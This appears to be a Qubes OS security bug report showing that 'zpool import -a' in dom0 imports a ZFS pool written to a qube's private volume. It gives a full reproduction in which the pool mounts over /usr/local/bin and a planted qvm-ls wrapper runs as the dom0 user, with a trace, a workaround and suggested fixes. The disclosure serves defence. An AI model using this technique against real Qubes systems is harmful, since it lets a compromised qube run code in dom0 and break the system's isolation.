TITLE: zfs: "zpool import -a" in dom0 mounts a pool a qube wrote to its volume [sec:mid]
TEMPLATE: Bug report (Markdown template)
TYPE: Bug
<!-- Everything below this line is the issue body. Replace <PROOF_URL> with the tracker permalink of proof-for-publish/QubesOS__qubes-issues__zpool-import-qube-volumes/README.md after publishing. -->

### Qubes OS release

R4.3.2, dom0 `zfs-2.4.4-1.fc41` from qubes-dom0-current

### Brief summary

With ZFS installed in dom0, `zpool import` without `-d` searches every block device for pools, including the volumes of qubes. A qube can write a ZFS pool to its private volume, and `zpool import -a` then imports it and mounts its datasets where the qube chose. Even the plain listing (`zpool import`) makes the dom0 kernel load the qube's pool.

Security grounds: a compromised qube controls the contents of its own private volume, and dom0 runs the qube's code once the user imports pools with `zpool import -a`: the qube's dataset mounts over `/usr/local/bin`, which comes before `/usr/bin` in dom0's `PATH`. This needs ZFS installed in dom0, which is opt-in; the qube can be on the default LVM pool and halted. Shown on R4.3.2 with the steps below: the dom0 user's `qvm-ls` ran a script from `test-vm`'s volume.

### Steps to reproduce

1. Install ZFS in dom0: `sudo qubes-dom0-update zfs zfs-dkms`, then `sudo modprobe zfs`.
2. Create a qube on the default pool: `qvm-create --label red --prop netvm='' test-vm`
3. In dom0, build a small pool whose dataset mounts at `/usr/local/bin`. It stands in for a pool that the qube writes itself:
   ```
   truncate -s 128M /tmp/pool.img
   loop=$(sudo losetup -f --show /tmp/pool.img)
   sudo zpool create -o cachefile=none -R /mnt/build evil $loop
   sudo zfs create -o mountpoint=/usr/local/bin evil/bin
   printf '#!/bin/sh\necho "this qvm-ls comes from test-vm" >&2\nexec /usr/bin/qvm-ls "$@"\n' | sudo tee /mnt/build/usr/local/bin/qvm-ls >/dev/null
   sudo chmod 755 /mnt/build/usr/local/bin/qvm-ls
   sudo zpool export evil
   sudo losetup -d $loop
   ```
4. Write it to the qube's private volume from inside the qube, delete dom0's copy and shut the qube down:
   ```
   qvm-run -p -u root test-vm 'cat > /dev/xvdb' < /tmp/pool.img
   rm /tmp/pool.img
   qvm-shutdown --wait test-vm
   ```
5. `sudo zpool import`, then `sudo zpool import -a`
6. `findmnt /usr/local/bin` and `qvm-ls --raw-list | head -1`

### Expected behavior

`zpool import` doesn't look inside qube volumes, just as dom0's LVM devices file and the udev rules in qubes-core-admin-linux keep other dom0 tools away from them.

### Actual behavior

`zpool import` offers the qube's pool from `test-vm`'s volume, and after `zpool import -a` the dom0 user's `qvm-ls` runs the qube's script:

```
	evil                                ONLINE
	  qubes_dom0-vm--test--vm--private  ONLINE
TARGET         SOURCE   FSTYPE OPTIONS
/usr/local/bin evil/bin zfs    rw,relatime,xattr,noacl,casesensitive
this qvm-ls comes from test-vm
```

### Additional information

Without `-d` or `ZPOOL_IMPORT_PATH`, [`zpool_find_import_blkid()`](https://github.com/openzfs/zfs/blob/zfs-2.4.4/lib/libzutil/os/linux/zutil_import_os.c#L296-L366) probes every device in `/proc/partitions` with libblkid, so the udev flags on qube volumes don't apply, and every pool it finds goes to the kernel for `spa_tryimport()`. Qube volumes on a ZFS pool are found the same way. Workaround: `zpool import -d /dev/disk/by-id`. Qube volumes have no links there, so it skipped the qube's pool while still finding a pool on a real disk. A fix could set a default search path for dom0, for example `ZPOOL_IMPORT_PATH` in the qubes-zfs package, or make OpenZFS skip devices that udev marks as ignored. Proof and logs: <PROOF_URL>

<details><summary>Observed trace: the steps above, typed as the dom0 user (R4.3.2, zfs 2.4.4)</summary>

```
+ sudo modprobe zfs
+ qvm-create --label red --prop netvm= test-vm
+ qvm-prefs test-vm qrexec_timeout 600
+ truncate -s 128M /tmp/pool.img
++ sudo losetup -f --show /tmp/pool.img
+ loop=/dev/loop2
+ sudo zpool create -o cachefile=none -R /mnt/build evil /dev/loop2
+ sudo zfs create -o mountpoint=/usr/local/bin evil/bin
+ printf '#!/bin/sh\necho "this qvm-ls comes from test-vm" >&2\nexec /usr/bin/qvm-ls "$@"\n'
+ sudo tee /mnt/build/usr/local/bin/qvm-ls
+ sudo chmod 755 /mnt/build/usr/local/bin/qvm-ls
+ sudo zpool export evil
+ sudo losetup -d /dev/loop2
+ qvm-run -p -u root test-vm 'cat > /dev/xvdb'
+ rm /tmp/pool.img
+ qvm-shutdown --wait test-vm
+ sudo zpool import
  pool: evil
    id: 7590912662264909213
 state: ONLINE
action: The pool can be imported using its name or numeric identifier.
config:

	evil                                ONLINE
	  qubes_dom0-vm--test--vm--private  ONLINE
+ sudo zpool import -a
+ sudo zpool status evil
+ grep -A1 -E '^\s+evil '
	evil                                ONLINE       0     0     0
	  qubes_dom0-vm--test--vm--private  ONLINE       0     0     0
+ findmnt /usr/local/bin
TARGET         SOURCE   FSTYPE OPTIONS
/usr/local/bin evil/bin zfs    rw,relatime,xattr,noacl,casesensitive
+ qvm-ls --raw-list
+ head -1
this qvm-ls comes from test-vm
anon-whonix
# zpool export evil; zpool import -d /dev/disk/by-id
no pools available to import
```

</details>

Written with AI assistance.
